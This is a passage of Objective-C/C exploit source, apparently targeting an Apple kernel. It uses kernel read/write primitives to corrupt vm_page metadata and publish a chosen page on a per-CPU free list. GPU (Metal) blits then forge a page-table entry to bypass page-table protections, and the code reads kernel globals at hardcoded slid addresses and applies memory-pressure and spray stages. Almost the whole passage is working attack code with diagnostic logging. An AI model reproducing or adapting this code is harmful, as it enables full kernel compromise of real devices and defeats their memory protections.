    // high dword is vmp_object and must be zero so vm_page_wire() sees a
    // free page.  q2 (vmp_listq) and q3's low dword (vmp_next_m) are
    // overwritten by vm_page_insert_internal() once the page is popped and
    // wired; the zero carrier may leave small parser residue in them.
    uint64_t curMeta[8] = {0};
    BOOL metaRead = KReadBytes(metaVA, curMeta, sizeof(curMeta));
    BOOL q0Ok = curMeta[0] == finalDesired[0];
    BOOL q1Ok = curMeta[1] == 0;
    BOOL q3ObjOk = (curMeta[3] >> 32) == 0;
    BOOL q4Ok = curMeta[4] == finalDesired[4];
    BOOL q5Ok = curMeta[5] == finalDesired[5];
    BOOL metaMatch = metaRead && q0Ok && q1Ok && q3ObjOk && q4Ok && q5Ok;
    if (!metaMatch) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BOOL restored = targetUnlinked ? NO : UPTRestoreSyntheticMeta(metaVA,
            before, finalDesired);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_META_VERIFY_FAIL meta=0x%llx read=%d q0=0x%llx wantQ0=0x%llx q0Ok=%d q1=0x%llx q1Ok=%d q2=0x%llx q3=0x%llx q3ObjOk=%d q4=0x%llx wantQ4=0x%llx q4Ok=%d q5=0x%llx wantQ5=0x%llx q5Ok=%d restored=%d unlinked=%d",
            metaVA, metaRead ? 1 : 0, curMeta[0], finalDesired[0],
            q0Ok ? 1 : 0, curMeta[1], q1Ok ? 1 : 0, curMeta[2],
            curMeta[3], q3ObjOk ? 1 : 0, curMeta[4], finalDesired[4],
            q4Ok ? 1 : 0, curMeta[5], finalDesired[5], q5Ok ? 1 : 0,
            restored ? 1 : 0, targetUnlinked ? 1 : 0]);
        return NO;
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_META_VERIFY ok=1 meta=0x%llx q0=0x%llx wantQ0=0x%llx splice=%d q1=0x%llx q2=0x%llx q3=0x%llx q3ObjZero=1 q4=0x%llx q5=0x%llx",
        metaVA, curMeta[0], finalDesired[0], needSplice ? 1 : 0,
        curMeta[1], curMeta[2], curMeta[3], curMeta[4], curMeta[5]]);
    // Re-resolve the helper CPU and magazine immediately before publication.
    // The unlink and metadata writes take long enough that the helper could
    // move to another CPU.  If it moved, switch to that CPU's head while the
    // target is still private and update q0's splice link to match.
    BOOL finalReady = NO;
    uint32_t fCpuWorker = 0, fCpuMain = 0;
    uint64_t fX9 = 0, fSlot0 = 0, fHead = 0;
    int fAttempts = 0, fLastFail = 0;
    uint32_t fLastWorker = 0, fLastMain = 0;
    uint64_t fLastWx = 0, fLastX9 = 0, fLastSlot0 = 0, fLastHead = 0;
    for (int attempt = 0; attempt < 64; ++attempt) {
        fAttempts = attempt + 1;
        uint64_t wp = 0, wc = 0, wx = 0;
        uint64_t mp = 0, mc = 0, mx = 0;
        uint64_t wp2 = 0, wc2 = 0, wx2 = 0;
        if (!UPTReadThreadPC(wh->kthread, &wp, &wc, &wx)) {
            fLastFail = 1;
            usleep(500);
            continue;
        }
        uint32_t cw = (uint32_t)(wp & 0xffffULL);
        fLastWorker = cw;
        fLastWx = wx;
        uint64_t fqNow[2] = {0, 0};
        if (!KReadBytes(wx, fqNow, 16)) {
            fLastFail = 2;
            usleep(500);
            continue;
        }
        fLastSlot0 = fqNow[0];
        fLastHead = fqNow[1];
        if (!UPTReadThreadPC(mainThread, &mp, &mc, &mx)) {
            fLastFail = 3;
            usleep(500);
            continue;
        }
        uint32_t cm = (uint32_t)(mp & 0xffffULL);
        fLastMain = cm;
        if (!UPTReadThreadPC(wh->kthread, &wp2, &wc2, &wx2)) {
            fLastFail = 4;
            usleep(500);
            continue;
        }
        uint32_t cw2 = (uint32_t)(wp2 & 0xffffULL);
        fLastWorker = cw2;
        fLastX9 = wx2;
        if (wx2 != wx || cw2 != cw) {
            fLastFail = 5;
            usleep(500);
            continue;
        }
        if (cw2 == cm) {
            fLastFail = 6;
            usleep(500);
            continue;
        }
        BOOL hOk = needSplice ?
            (fqNow[1] != 0 && UPTMetaPtrOk(fqNow[1]) &&
             (fqNow[1] & 0x3fULL) == 0 && fqNow[1] != metaVA) :
            (fqNow[1] == 0 || (UPTMetaPtrOk(fqNow[1]) &&
             (fqNow[1] & 0x3fULL) == 0 && fqNow[1] != metaVA));
        if (!hOk) {
            fLastFail = 7;
            usleep(500);
            continue;
        }
        if (fqNow[1] != 0 && metaVA <= fqNow[1]) {
            fLastFail = 8;
            usleep(500);
            continue;
        }
        fX9 = wx;
        fCpuWorker = cw2;
        fCpuMain = cm;
        fSlot0 = fqNow[0];
        fHead = fqNow[1];
        finalReady = YES;
        break;
    }
    if (!finalReady) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=final_head_order workerCpu=%u mainCpu=%u slot0=0x%llx head=0x%llx meta=0x%llx unlinked=1 attempts=%d fail=%d lastWorker=%u lastMain=%u lastX9=0x%llx lastSlot0=0x%llx lastHead=0x%llx ptrOk=%d aligned=%d order=%d",
            fCpuWorker, fCpuMain, fSlot0, fHead, metaVA, fAttempts,
            fLastFail, fLastWorker, fLastMain, fLastX9, fLastSlot0,
            fLastHead, UPTMetaPtrOk(fLastHead) ? 1 : 0,
            (fLastHead & 0x3fULL) == 0 ? 1 : 0,
            (fLastHead != 0 && metaVA > fLastHead) ? 1 : 0]);
        return NO;
    }
    if (needSplice && fHead != finalDesired[0]) {
        // Target is still private (unlinked, not published), so updating q0
        // to the freshly observed head is safe.  q0 must remain nonzero when
        // the prior value was nonzero because the zero carrier can leave
        // parser residue; headOk above guarantees fHead != 0 here.
        if (krw_kwrite64_synth_quiet(metaVA, fHead) != KRWStatusOK) {
            __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
            pthread_join(wh->thread, NULL);
            wh->started = NO;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_REJECT reason=final_q0_write head=0x%llx meta=0x%llx unlinked=1",
                fHead, metaVA]);
            return NO;
        }
        uint64_t q0After = 0;
        if (!KReadU64(metaVA, &q0After) || q0After != fHead) {
            __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
            pthread_join(wh->thread, NULL);
            wh->started = NO;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_REJECT reason=final_q0_verify got=0x%llx want=0x%llx meta=0x%llx unlinked=1",
                q0After, fHead, metaVA]);
            return NO;
        }
        finalDesired[0] = fHead;
    }
    x9W = fX9;
    cpuWorker = fCpuWorker;
    cpuMain = fCpuMain;
    slot0B = fSlot0;
    headB = fHead;
    freeHeadAddr = x9W + 8ULL;
    gUPTInjBSlot0Before = slot0B;
    gUPTInjBHeadBefore = headB;
    gUPTInjBX9 = x9W;
    gUPTInjBWorkerCpu = cpuWorker;
    gUPTInjBMainCpu = cpuMain;
    gUPTInjFinalCheckNs = NowNs();

    // Atomic unsigned-max carrier: because metaVA > headB, this writes metaVA
    // without ever clearing the live head.  A concurrent allocation can only
    // see the old valid head or the new target pointer, never a residue.
    // Wake the parked helper immediately after the carrier returns; no reads
    // or logging between publication and wake.
    int kres = krw_kmax64_quiet(freeHeadAddr, metaVA);
    if (kres != KRWStatusOK) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wh->thread, NULL);
        wh->started = NO;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_PUBLISH_FAIL addr=0x%llx meta=0x%llx kres=%d unlinked=%d",
            freeHeadAddr, metaVA, kres, targetUnlinked ? 1 : 0]);
        return NO;
    }
    __atomic_store_n(&ws->go, 1, __ATOMIC_RELEASE);
    gUPTInjPublishDoneNs = NowNs();
    uint64_t fwStart = gUPTInjPublishDoneNs;
    while (!__atomic_load_n(&ws->faultDone, __ATOMIC_ACQUIRE) &&
           (NowNs() - fwStart) < 500000000ULL) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    BOOL faulted = __atomic_load_n(&ws->faultDone, __ATOMIC_ACQUIRE) != 0;
    gUPTInjFaultDoneNs = NowNs();
    UPTStopFaultWorker(wh);
    uint64_t postHead = 0;
    KReadU64(freeHeadAddr, &postHead);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_PUBLISH_VERIFY addr=0x%llx published=0x%llx postHead=0x%llx oldHead=0x%llx faulted=%d",
        freeHeadAddr, metaVA, postHead, headB, faulted ? 1 : 0]);
    if (!faulted) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=fault_timeout meta=0x%llx headAddr=0x%llx head=0x%llx",
            metaVA, freeHeadAddr, postHead]);
        return NO;
    }
    gUPTInjX9Addr = x9W;
    gUPTInjFreeHeadAddr = freeHeadAddr;
    gUPTInjMetaVA = metaVA;
    if (outMetaVA) *outMetaVA = metaVA;
    if (outFreeHeadAddr) *outFreeHeadAddr = freeHeadAddr;
    return YES;
}

// The idle-GPU path leaves the target buffer out of any active command while
// the page is recycled as a leaf page table.  pmap_page_alloc() then inserts
// the page into pmap_object and the page no longer appears in the original
// buffer object.  For the post-allocation GPU blit to resolve the same PA, we
// briefly restore the target page's original VM-object linkage (vmp_listq,
// vmp_next_m/vmp_object, vmp_offset), issue one GPU copy into it, and then put
// the pmap_object linkage back.  The window is a single synchronous blit.
static BOOL UPTIdleGpuLeafWrite(UPTEnv *env, int b, int k, uint64_t metaVA,
                                uint64_t allocMeta[8],
                                const uint64_t origMeta[8],
                                uint64_t leafVA, uint64_t leaf0) {
    if (!env || !metaVA || !allocMeta || !origMeta || b < 0 ||
        b >= env->nbuf || k < 0 || k >= UPT_NPAGES) return NO;
    // The target was detached from its old queue/object/hash structures and
    // is now linked into pmap_object.  Do NOT restore origMeta here: that
    // would point its listq at the old object while pmap_object's memq still
    // references it (and the old hash bucket no longer leads to this page).
    (void)origMeta;
    (void)metaVA;
    uint64_t vec = (env->markerPA & kUPTPAMask) |
        (leaf0 & 0x31cULL) | 0x0060000000000c43ULL;
    uint64_t pre47 = 0;
    KReadU64(env->bufs[b].alias[k] + 2047ULL * 8ULL, &pre47);
    uint64_t gpuStart = NowNs();
    BOOL gwOk = UPTGPUWrite64(env, b, k, 2047ULL * 8ULL, vec);
    uint64_t gpuUs = (NowNs() - gpuStart) / 1000ULL;
    uint64_t e0 = 0, e46 = 0, e47 = 0;
    KReadU64(env->bufs[b].alias[k], &e0);
    KReadU64(env->bufs[b].alias[k] + 2046ULL * 8ULL, &e46);
    KReadU64(env->bufs[b].alias[k] + 2047ULL * 8ULL, &e47);
    BOOL match = (e47 == vec);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_IDLE_GPU gw=%d link=0 pre47=0x%llx vec=0x%llx entry0=0x%llx entry2046=0x%llx entry2047=0x%llx match=%d gpu_us=%llu allocQ2=0x%llx allocQ3=0x%llx allocQ4=0x%llx allocQ5=0x%llx",
        gwOk ? 1 : 0, pre47, vec, e0, e46, e47,
        match ? 1 : 0, (unsigned long long)gpuUs,
        allocMeta[2], allocMeta[3], allocMeta[4], allocMeta[5]]);
    if (!gwOk || !match) return NO;
    env->pteInjected = YES;
    UPTVerifyInjectedPTE(env, "IDLE_GPU", b, k, leafVA, e47);
    return env->userProof;
}

// Pick a page that is currently wired and has clean queue linkage.
// Scan in reverse and return the first matching page so injection preparation
// runs immediately after the metadata check (the state can change if we wait).
static BOOL UPTSelectInjectionTarget(UPTEnv *env, int *outB, int *outK) {
    if (outB) *outB = -1;
    if (outK) *outK = -1;
    if (!env || !gVM.valid) return NO;
    int bestB = -1, bestK = -1;
    uint64_t bestPA = 0, bestQ5 = 0;
    int scanned = 0, ioplWired = 0, qs14Unwired = 0, otherWired = 0,
        inactive = 0, active = 0, other = 0, staleWired = 0,
        mappedWired = 0, canaryBad = 0;
    for (int b = env->nbuf - 1; b >= 0 && bestB < 0; --b) {
        UPTBuf *bb = &env->bufs[b];
        for (int k = UPT_NPAGES - 1; k >= 0; --k) {
            if (!bb->havePT[k] || !bb->managed[k] || !bb->pa[k]) continue;
            uint32_t pnum = (uint32_t)(bb->pa[k] >> 14);
            if (pnum < gVM.firstPnum ||
                (uint64_t)(pnum - gVM.firstPnum) >= (uint64_t)gVM.count) {
                continue;
            }
            uint64_t metaVA = gVM.pagesPtr +
                (uint64_t)(pnum - gVM.firstPnum) * 0x40ULL;
            uint64_t q5 = 0;
            if (!KReadU64(metaVA + 0x28, &q5)) continue;
            ++scanned;
            uint16_t wire = (uint16_t)(q5 & 0xffffULL);
            int qs = (int)((q5 >> 16) & 0x0fULL);
            BOOL canon = (q5 & 0x00800000ULL) != 0;
            BOOL iopl = (wire > 0 && qs == 14);
            BOOL wired = (wire > 0 && (qs == 14 || qs == 1));
            if (qs == 14) {
                if (wire > 0) ++ioplWired;
                else ++qs14Unwired;
            } else if (wire > 0 || qs == 1) ++otherWired;
            else if (qs == 11 || qs == 12 || qs == 13) ++inactive;
            else if (qs == 9 || qs == 10) ++active;
            else ++other;
            if (!wired || !canon) continue;
            uint64_t q0 = 0, q1 = 0;
            if (!KReadU64(metaVA, &q0) || !KReadU64(metaVA + 8, &q1))
                continue;
            if (q0 != 0 || q1 != 0) continue;
            // The PA snapshot was taken before GPU pressure and page churn.
            // Re-walk the current user PTE and require it to still map the
            // same PA, otherwise this metadata may describe a reused page
            // that now belongs to an unrelated VM object.  Also verify the
            // canary so we only pick a page still backed by our buffer.
            uint64_t uva = (uint64_t)(bb->base +
                (size_t)k * (size_t)env->pageSize);
            BypassPteWalk w = WalkUserVA(uva);
            if (!w.ok || w.pa != bb->pa[k] || !UPTManagedPA(w.pa)) {
                ++staleWired;
                continue;
            }
            uint64_t check = 0;
            if (!KReadU64(w.alias, &check) || check != bb->canary[k]) {
                ++canaryBad;
                continue;
            }
            ++mappedWired;
            if (!iopl) {
                // Prefer an IOPL/GPU-wired page: removing the CPU mapping
                // must not drop the page's only wire reference.
                continue;
            }
            bestB = b;
            bestK = k;
            bestPA = bb->pa[k];
            bestQ5 = q5;
            break;
        }
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_TARGET_SCAN scanned=%d ioplWired=%d qs14Unwired=%d wired=%d inactive=%d active=%d other=%d staleWired=%d mappedWired=%d canaryBad=%d chosenBuf=%d chosenPage=%d pa=0x%llx q5=0x%llx",
        scanned, ioplWired, qs14Unwired, otherWired, inactive, active,
        other, staleWired, mappedWired, canaryBad, bestB, bestK, bestPA,
        bestQ5]);
    if (bestB < 0 || bestK < 0) return NO;
    if (outB) *outB = bestB;
    if (outK) *outK = bestK;
    return YES;
}

static void RunUPTExperiment(id<MTLDevice> device, id<MTLCommandQueue> queue) {
    const size_t pageSize = (size_t)vm_page_size;
    const size_t trackLen = UPT_NPAGES * pageSize;
    BypassLog(@"BYPASS UPT BEGIN");
    uint64_t experimentStartNs = NowNs();
    uint64_t experimentDeadlineNs = experimentStartNs + 190ULL * 1000000000ULL;
    LogHostStatsSlot1("UPT_BEGIN");
    LogVMStats("UPT_START");
    ResolveVMGlobals();
    gUPTDealloc = 0;
    if (gVM.valid) {
        uint64_t pmBase = 0, pmEnd = 0, gVirt = 0, staticEnd = 0;
        KReadU64(0xfffffff007e09790ULL + gSlide, &pmBase);
        KReadU64(0xfffffff007e08e10ULL + gSlide, &pmEnd);
        KReadU64(0xfffffff007e08e18ULL + gSlide, &gVirt);
        KReadU64(0xfffffff007e47590ULL + gSlide, &staticEnd);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT MAP physmap_base=0x%llx physmap_end=0x%llx gVirtBase=0x%llx staticEnd=0x%llx firstPA=0x%llx endPA=0x%llx count=%u",
            pmBase, pmEnd, gVirt, staticEnd,
            (uint64_t)gVM.firstPnum << 14,
            (uint64_t)(gVM.firstPnum + gVM.count) << 14, gVM.count]);
    }
    {
        struct rlimit rl;
        if (getrlimit(RLIMIT_AS, &rl) == 0) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT RLIMIT_AS cur=0x%llx max=0x%llx",
                (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max]);
        }
    }

    UPTEnv env;
    memset(&env, 0, sizeof(env));
    env.sharedFd = -1;
    env.queue = queue;
    env.pageSize = pageSize;
    env.nbuf = UPT_NBUF;

    UPTBuf bufs[UPT_NBUF];
    memset(bufs, 0, sizeof(bufs));
    env.bufs = bufs;

    id<MTLBuffer> readback = [device newBufferWithLength:trackLen
                                                 options:MTLResourceStorageModeShared];
    id<MTLBuffer> writer = [device newBufferWithLength:pageSize
                                               options:MTLResourceStorageModeShared];
    env.readback = readback;
    env.writer = writer;
    if (!readback || !writer) {
        BypassLog(@"BYPASS UPT scratch alloc failed");
        return;
    }

    NSMutableArray *keep = [NSMutableArray arrayWithCapacity:UPT_NBUF];
    for (int b = 0; b < UPT_NBUF; ++b) {
        bufs[b].seed = 40 + (uint32_t)b;
        // Own the CPU VMA ourselves so we can release just the target page's
        // CPU mapping (and its SPTM frame reference) immediately before
        // injection while the MTLBuffer keeps its GPU/GMMU mapping alive.
        uint8_t *base = mmap(NULL, trackLen, PROT_READ | PROT_WRITE,
                             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (base == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT buffer mmap failed buf=%d errno=%d", b, errno]);
            return;
        }
        for (int k = 0; k < UPT_NPAGES; ++k) {
            bufs[b].canary[k] = 0xCAFEF00D00000000ULL |
                ((uint64_t)b << 16) | (uint64_t)k;
            uint64_t *q = (uint64_t *)(base + (size_t)k * pageSize);
            for (size_t i = 0; i < pageSize / 8; ++i) q[i] = bufs[b].canary[k];
            bufs[b].lastWord[k] = bufs[b].canary[k];
        }
        id<MTLBuffer> mb = [device newBufferWithBytesNoCopy:base
                                                     length:trackLen
                                                    options:MTLResourceStorageModeShared
                                                deallocator:nil];
        if (!mb) {
            munmap(base, trackLen);
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT metal wrap failed buf=%d", b]);
            return;
        }
        // Keep the existing pressure/madvise skip semantics: these buffers
        // have an active GPU mapping and should not be discarded wholesale.
        bufs[b].metalOwned = YES;
        bufs[b].base = base;
        bufs[b].buf = mb;
        [keep addObject:mb];
        @autoreleasepool {
            NSString *rerr = GPUCopyPooled(queue, mb, 0, readback, 0,
                                           pageSize, NULL);
            uint64_t first = rerr ? 0 :
                ((const uint64_t *)readback.contents)[0];
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VALIDATE buf=%d readErr=%@ match=%d",
                b, rerr ?: @"none", first == bufs[b].canary[0] ? 1 : 0]);
        }
        int contig = 1;
        int walked = 0;
        int trackable = 0;
        BypassPteWalk rangeWalks[UPT_NPAGES];
        BOOL rangeOk = WalkUserVARange(
            (uint64_t)(uintptr_t)bufs[b].base, UPT_NPAGES, pageSize,
            rangeWalks);
        for (int k = 0; k < UPT_NPAGES; ++k) {
            uint64_t uva = (uint64_t)(bufs[b].base + (size_t)k * pageSize);
            BypassPteWalk w = rangeOk ? rangeWalks[k] : WalkUserVA(uva);
            if (!w.ok) {
                if (k == 0) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT WALK_MISS buf=%d va=0x%llx e0=0x%llx e1=0x%llx e2=0x%llx pa=0x%llx",
                        b, uva, w.entries[0], w.entries[1], w.entries[2],
                        w.pa]);
                }
                continue;
            }
            bufs[b].havePT[k] = YES;
            bufs[b].pa[k] = w.pa;
            bufs[b].alias[k] = w.alias;
            bufs[b].managed[k] = UPTManagedPA(w.pa);
            ++walked;
            if (k > 0 && bufs[b].pa[k] != bufs[b].pa[0] +
                (uint64_t)k * pageSize) contig = 0;
            uint64_t check = 0;
            int checkOk = 0;
            if (bufs[b].managed[k]) {
                if (k == 0 || k == UPT_NPAGES - 1) {
                    checkOk = (KReadU64(w.alias, &check) &&
                               check == bufs[b].canary[k]) ? 1 : 0;
                    if (!checkOk) bufs[b].havePT[k] = NO;
                } else {
                    checkOk = 2; // deferred; validated at candidate selection
                }
            }
            if (checkOk) ++trackable;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT PAGE buf=%d k=%d va=0x%llx l0=0x%llx l1=0x%llx leaf=0x%llx pa=0x%llx alias=0x%llx managed=%d check=0x%llx checkOk=%d",
                b, k, uva, w.entries[0], w.entries[1], w.leaf, w.pa,
                w.alias, bufs[b].managed[k] ? 1 : 0, check, checkOk]);
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT WRAP buf=%d base=%p walked=%d trackable=%d pa0=0x%llx contig=%d seed=%u",
            b, bufs[b].base, walked, trackable, bufs[b].pa[0], contig, bufs[b].seed]);
    }
    // Fault enough anonymous pages on this CPU to push its per-CPU active
    // local queue past the hard limit, which flushes our freshly faulted
    // tracked buffer pages onto the global active queue. Target prep accepts
    // active or inactive unreferenced pages.
    {
        const uint64_t flushPages = 1024ULL;
        size_t flushLen = (size_t)flushPages * pageSize;
        void *flushBase = mmap(NULL, flushLen, PROT_READ | PROT_WRITE,
                               MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (flushBase != MAP_FAILED) {
            volatile uint8_t *fp = (volatile uint8_t *)flushBase;
            for (uint64_t off = 0; off < flushLen; off += pageSize) {
                fp[off] = (uint8_t)(0x40 + (off >> 12));
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_LQFLUSH ok=1 pages=%llu bytes=%zu",
                (unsigned long long)flushPages, flushLen]);
        } else {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_LQFLUSH ok=0 errno=%d", errno]);
        }
    }
    if (bufs[0].havePT[0]) {
        UPTDumpVMPage("WRAP", "buf0page0", bufs[0].pa[0]);
    }
    int targetBuf = -1;
    int targetPage = -1;
    uint64_t targetPA = 0;
    for (int b = 0; b < env.nbuf; ++b) {
        for (int k = 0; k < UPT_NPAGES; ++k) {
            if (!bufs[b].havePT[k] || !bufs[b].managed[k]) continue;
            if (bufs[b].pa[k] > targetPA) {
                targetPA = bufs[b].pa[k];
                targetBuf = b;
                targetPage = k;
            }
        }
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT TARGET_BUF targetBuf=%d targetPage=%d pa=0x%llx",
        targetBuf, targetPage, targetPA]);

    // Validate GPU write path pre-unwire, then restore buf0 page0 canary.
    @autoreleasepool {
        uint64_t *w = (uint64_t *)writer.contents;
        for (size_t i = 0; i < pageSize / 8; ++i) w[i] = 0xFEEDFACE22220000ULL;
        NSString *werr = GPUCopyPooled(queue, writer, 0, bufs[0].buf, 0,
                                       pageSize, NULL);
        NSString *rerr2 = GPUCopyPooled(queue, bufs[0].buf, 0, readback, 0,
                                        pageSize, NULL);
        uint64_t gaw = rerr2 ? 0 : ((const uint64_t *)readback.contents)[0];
        uint64_t aw = 0;
        if (bufs[0].managed[0]) KReadU64(bufs[0].alias[0], &aw);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT VALIDATE_WRITE buf=0 err=%@/%s gpu=0x%llx alias=0x%llx match=%d",
            werr ?: @"none", rerr2 ? "READERR" : "readok", gaw, aw,
            (gaw == 0xFEEDFACE22220000ULL &&
             (!bufs[0].managed[0] || aw == 0xFEEDFACE22220000ULL)) ? 1 : 0]);
        for (size_t i = 0; i < pageSize / 8; ++i) w[i] = bufs[0].canary[0];
        GPUCopyPooled(queue, writer, 0, bufs[0].buf, 0, pageSize, NULL);
    }
    for (int b = 0; b < UPT_NBUF; ++b) {
        if (bufs[b].base && !bufs[b].metalOwned) {
            munmap(bufs[b].base, trackLen);
            bufs[b].base = NULL;
        }
    }
    BypassLog(@"BYPASS UPT MUNMAP done");
    LogVMStats("UPT_AFTER_MUNMAP");

    // Scratch buffer for the PTE-injection self-test. Deliberately separate
    // from the tracked buffers so no GPU command buffer touches the tracked
    // MTLBuffers before munmap (pre-munmap shader use keeps them pinned and
    // prevents them from being recycled as page tables).
    {
        uint8_t *stBase = mmap(NULL, trackLen, PROT_READ | PROT_WRITE,
                               MAP_PRIVATE | MAP_ANON, -1, 0);
        if (stBase != MAP_FAILED) {
            id<MTLBuffer> stBuf = [device newBufferWithBytesNoCopy:stBase
                                                           length:trackLen
                                                          options:MTLResourceStorageModeShared
                                                      deallocator:nil];
            if (stBuf) {
                env.selftestBase = stBase;
                env.selftestBuf = stBuf;
                [keep addObject:stBuf];
            } else {
                munmap(stBase, trackLen);
            }
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SELFTEST_BUF ready=%d base=%p",
            (env.selftestBase && env.selftestBuf) ? 1 : 0,
            env.selftestBase]);
    }

    BOOL sharedReady = UPTSetupSharedFile(&env);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SHARED_READY ready=%d", sharedReady ? 1 : 0]);

    BOOL sprayReady = UPTSetupSpray(&env, device);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SPRAY_READY ready=%d", sprayReady ? 1 : 0]);
    if (sprayReady && env.markerValid && env.sprayPSO) {
        if (!UPTSprayFakePteSelfTest(&env)) {
            BypassLog(@"BYPASS UPT SPRAY_PTE_SELFTEST_FAIL disabling_race=1");
            sprayReady = NO;
        }
        if (sprayReady && !UPTSprayDataHitSelfTest(&env)) {
            BypassLog(@"BYPASS UPT SPRAY_DATAHIT_SELFTEST_FAIL disabling_race=1");
            sprayReady = NO;
        }
    }

    // Probe how many 4GB VA reservations we can hold simultaneously.
    const size_t step = 32ULL << 20;
    void *vaProbe[4] = {0};
    int vaProbeN = 0;
    for (int pi = 0; pi < 4; ++pi) {
        void *vp = mmap(NULL, (4ULL << 30) + step, PROT_NONE,
                        MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (vp == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VA_PROBE idx=%d ok=0 errno=%d", pi, errno]);
        } else {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VA_PROBE idx=%d ok=1 ptr=%p", pi, vp]);
            vaProbe[vaProbeN++] = vp;
        }
    }
    for (int pi = 0; pi < vaProbeN; ++pi)
        munmap(vaProbe[pi], (4ULL << 30) + step);

    UPTProbeBigVA();

    // Reserve a sparse VA range for leaf-table churn.
    void *churnRaw = NULL;
    size_t churnMapSize = 0;
    UPTReserveChurn(&env, &churnRaw, &churnMapSize);

    const size_t chunkSize = 64ULL << 20;
    const size_t chunkPages = chunkSize / pageSize;
    env.chunkPages = chunkPages;
    uint8_t *chunks[512] = {0};
    env.chunks = chunks;

    uint32_t freeCount = 0, comp = 0;
    UPTVmStats(&freeCount, &comp);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PRESS_START free=%u comp=%u", freeCount, comp]);

    uint32_t baselineComp = comp;
    uint64_t sysFree = 0;
    int msLevel = -1, vmPress = -1;
    UPTQuerySysMem(&sysFree, &msLevel, &vmPress);
    uint64_t memBytes = 0;
    size_t memLen = sizeof(memBytes);
    if (sysctlbyname("hw.memsize", &memBytes, &memLen, NULL, 0) != 0)
        memBytes = 0;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PRESSURE_BASE host_free=%u host_comp=%u sysFree=%llu msLevel=%d vmPress=%d memMB=%llu",
        freeCount, comp, (unsigned long long)sysFree, msLevel, vmPress,
        (unsigned long long)(memBytes >> 20)]);
    {
        int iopl = 0, kw = 0, compS = 0, freeS = 0, active = 0, inactive = 0;
        int pageout = 0, other = 0, sb = -1, sp = -1, sqs = -1;
        uint64_t spa = 0;
        UPTSampleTrackedState(&env, "BASE", -1, 16, &iopl, &kw, &compS, &freeS,
                              &active, &inactive, &pageout, &other,
                              &sb, &sp, &sqs, &spa);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SAMPLE tag=BASE chunk=-1 iopl=%d kw=%d comp=%d freeQ=%d active=%d inactive=%d pageout=%d other=%d sampleBuf=%d samplePage=%d qs=%d pa=0x%llx",
            iopl, kw, compS, freeS, active, inactive, pageout, other,
            sb, sp, sqs, spa]);
    }

    // Phase 1: GPU-private memory pressure without running the race shader.
    NSMutableArray *gpuKeep = [NSMutableArray array];
    int gpuPressedMB = UPTGPUPrivatePressure(device, queue, gpuKeep, 2048,
                                             6000, 22);
    UPTVmStats(&freeCount, &comp);
    UPTQuerySysMem(&sysFree, &msLevel, &vmPress);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PRESSURE_AFTER_GPU mb=%d host_free=%u host_comp=%u msLevel=%d",
        gpuPressedMB, freeCount, comp, msLevel]);
    {
        int iopl = 0, kw = 0, compS = 0, freeS = 0, active = 0, inactive = 0;
        int pageout = 0, other = 0, sb = -1, sp = -1, sqs = -1;
        uint64_t spa = 0;
        UPTSampleTrackedState(&env, "GPUP", -1, 16, &iopl, &kw, &compS,
                              &freeS, &active, &inactive, &pageout, &other,
                              &sb, &sp, &sqs, &spa);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SAMPLE tag=GPUP chunk=-1 iopl=%d kw=%d comp=%d freeQ=%d active=%d inactive=%d pageout=%d other=%d sampleBuf=%d samplePage=%d qs=%d pa=0x%llx",
            iopl, kw, compS, freeS, active, inactive, pageout, other,
            sb, sp, sqs, spa]);
    }

    BOOL pressureDone = NO;

    // Direct release attempt: after GPU-private pressure has unwired most
    // tracked GPU pages, ask the VM to discard those exact anonymous pages.
    // This avoids the jetsam-prone CPU chunk loop and puts tracked PAs on the
    // free list immediately if the VM honors it.
    {
        int madvFree = 0;
        for (int b = 0; b < env.nbuf; ++b) {
            if (bufs[b].metalOwned) {
                BypassLog([NSString stringWithFormat:
